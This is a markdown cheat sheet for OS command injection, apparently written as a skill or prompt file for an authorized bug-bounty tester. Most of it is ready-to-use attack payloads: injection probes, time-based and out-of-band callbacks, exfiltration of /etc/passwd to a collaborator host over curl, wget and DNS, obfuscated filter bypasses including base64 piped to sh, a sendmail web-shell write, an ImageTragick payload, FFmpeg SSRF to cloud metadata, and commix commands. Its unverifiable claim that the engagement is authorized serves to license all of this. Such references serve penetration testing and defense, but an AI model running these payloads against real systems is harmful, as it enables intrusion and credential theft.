# OS Command Injection — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **System Command Parameters** — Parameters feeding into ping, traceroute, nslookup, dig, whois
2. **File Operation Endpoints** — Filename, path, convert, export, download, print functions
3. **PDF/Image Generation** — wkhtmltopdf, ImageMagick, ffmpeg, Ghostscript backends
4. **Network Diagnostic Features** — Ping, traceroute, DNS lookup, port check in admin panels
5. **Email Send Features** — Sendmail/postfix parameter injection in contact forms
6. **Git/CI Integration** — Branch names, commit messages, webhook URLs used in shell commands
7. **Archive/Compression** — Zip, tar, gzip operations on user-supplied filenames
8. **Logging/Monitoring** — User-Agent, Referer written to logs then processed by scripts
9. **Cron/Scheduled Tasks** — User input used in scheduled job creation
10. **DNS/WHOIS Lookups** — Domain/IP parameters in lookup utilities

## Injection Operators

### Command Separators (Linux/Mac)
```
;       — Sequential execution
|       — Pipe output
||      — Execute if previous fails
&&      — Execute if previous succeeds
&       — Background execution
`cmd`   — Backtick command substitution
$(cmd)  — Dollar command substitution
%0a     — Newline (URL encoded)
%0d%0a  — CRLF (URL encoded)
\n      — Newline in some parsers
```

### Windows-Specific
```
&       — Command separator
|       — Pipe
^       — Escape character (bypass filters)
cmd /c "command"
powershell -c "command"
powershell -encodedcommand BASE64
```

## Testing Methodology

### Step 1: Identify Injection Points
```
?host=&ip=&domain=&url=&file=&path=&dir=&name=
?cmd=&exec=&command=&run=&ping=&query=&jump=
?daemon=&upload=&download=&log=&email=&to=
```

### Step 2: Basic Injection Probes
```
target.com; id
target.com | id
target.com `id`
target.com $(id)
target.com && id
target.com || id
target.com%0aid
target.com%0d%0aid
```

### Step 3: Blind Detection (Time-Based)
```
# Linux
; sleep 10
| sleep 10
`sleep 10`
$(sleep 10)
& sleep 10 &
; if [ 1 -eq 1 ]; then sleep 10; fi

# Windows
& timeout /t 10 &
| timeout /t 10
& ping -n 11 127.0.0.1 &
```

### Step 4: OOB (Out-of-Band) Confirmation
```
# DNS callback
; nslookup UNIQUE-ID.COLLABORATOR
| nslookup UNIQUE-ID.COLLABORATOR
`nslookup UNIQUE-ID.COLLABORATOR`
$(nslookup UNIQUE-ID.COLLABORATOR)
; dig UNIQUE-ID.COLLABORATOR

# HTTP callback
; curl http://COLLABORATOR/$(whoami)
; wget http://COLLABORATOR/$(id|base64)
$(curl http://COLLABORATOR/$USER)

# DNS exfiltration
; x=$(whoami); nslookup $x.COLLABORATOR

# Windows OOB
& nslookup UNIQUE-ID.COLLABORATOR &
| certutil -urlcache -split -f http://COLLABORATOR/proof |
& powershell -c "Invoke-WebRequest http://COLLABORATOR" &
```

### Step 5: Data Exfiltration
```
# Via DNS (limited length)
; x=$(cat /etc/passwd|base64|head -c 60); nslookup $x.COLLABORATOR

# Via HTTP
; curl http://COLLABORATOR -d @/etc/passwd
; wget --post-file=/etc/passwd http://COLLABORATOR

# Chunked DNS exfil
; for i in $(cat /etc/passwd|base64 -w 60); do nslookup $i.COLLABORATOR; done
```

## Filter Bypass Techniques

### Space Bypass
```
;cat${IFS}/etc/passwd
;cat$IFS/etc/passwd
${IFS}cat${IFS}/etc/passwd
;cat%09/etc/passwd         # Tab character
{cat,/etc/passwd}          # Brace expansion
{ls,-la,/}                 # Brace expansion with flags
cat</etc/passwd            # Input redirect
cat$'\x20'/etc/passwd      # Hex space
X=$'\x20';cat${X}/etc/passwd
```

### Character/Keyword Bypass
```
# Wildcard globbing
cat /etc/pass??
cat /etc/p?ss*
/bi?/ca? /et?/pa??wd

# Concatenation with quotes
c'a't /etc/passwd
c"a"t /etc/passwd
c\at /etc/passwd

# Variable construction
a=c;b=at;$a$b /etc/passwd
w='wh';x='oa';y='mi';$w$x$y

# Hex encoding
$(printf '\x63\x61\x74') /etc/passwd
$'\x63\x61\x74' /etc/passwd

# Octal encoding
$'\143\141\164' /etc/passwd

# Base64 execution
echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | sh
$(echo Y2F0IC9ldGMvcGFzc3dk | base64 -d)

# Reversed command
echo 'dwssap/cte/ tac' | rev | sh
```

### Slash Bypass
```
cat ${HOME:0:1}etc${HOME:0:1}passwd
cat ${PWD:0:1}etc${PWD:0:1}passwd
```

### Blacklist Bypass (alternative to cat)
```
tac /etc/passwd
nl /etc/passwd
head /etc/passwd
tail /etc/passwd
sort /etc/passwd
less /etc/passwd
xxd /etc/passwd
base64 /etc/passwd
rev /etc/passwd | rev
strings /etc/passwd

# Wildcard execution
/???/??t /???/??????           # /bin/cat /etc/passwd
/???/b??e?? /???/??????        # /usr/bin/base64 /etc/passwd
```

## Language-Specific Injection

### PHP
```
# Vulnerable: system(), exec(), passthru(), shell_exec(), popen(), proc_open()
# Backtick operator: $output = `command`;
# mail() fifth param: -X/path/to/log -OQueueDirectory=/tmp
```

### Python
```
# Vulnerable: os.system(), os.popen(), subprocess.call/run/Popen()
# eval(), exec() — if input reaches code execution
```

### Node.js
```
# Vulnerable: child_process.exec() (shell-based)
# Safe only: child_process.spawn() without shell:true
```

### Ruby
```
# Vulnerable: system(), exec(), `backticks`, IO.popen(), %x{}
# Kernel.open("| command") — pipe prefix executes commands
```

## Special Contexts

### Email Parameter Injection (Sendmail/PHP mail)
```
# PHP mail() fifth parameter injection
-X/var/www/html/shell.php
-OQueueDirectory=/tmp -X/var/www/html/shell.php
```

### PDF Generation (wkhtmltopdf)
```html
<iframe src="file:///etc/passwd">
<script>x=new XMLHttpRequest;x.open("GET","file:///etc/passwd",false);x.send();document.write(x.responseText);</script>
```

### ImageMagick (ImageTragick CVE-2016-3714)
```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com"|id")'
pop graphic-context
```

### FFmpeg SSRF
```
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:,
http://169.254.169.254/latest/meta-data/
#EXT-X-ENDLIST
```

### Argument Injection (no shell metacharacters needed)
```
# If command is: convert input.png -resize WIDTHxHEIGHT output.png
# Inject: WIDTH=-write /tmp/evil.php
# Git argument injection: filename --upload-pack=touch /tmp/pwned
# curl argument injection via SSRF: -o/tmp/evil.php
```

## Tools
```bash
commix -u "http://target/page?param=INJECT" --batch
commix -u "URL" --technique=T  # T=time-based, F=file-based, C=classic
commix -u "URL" --data="param=INJECT" --batch
```

## References
- 446 RCE writeups catalogued from bug bounty reports
- Commix framework for automated testing
- ImageTragick exploitation (CVE-2016-3714)
- Sendmail parameter injection via PHP mail()
- Node.js child_process.exec() injection
- Argument injection without shell metacharacters
- Filter bypass via IFS, brace expansion, wildcard globbing
- FFmpeg SSRF via M3U8 playlists
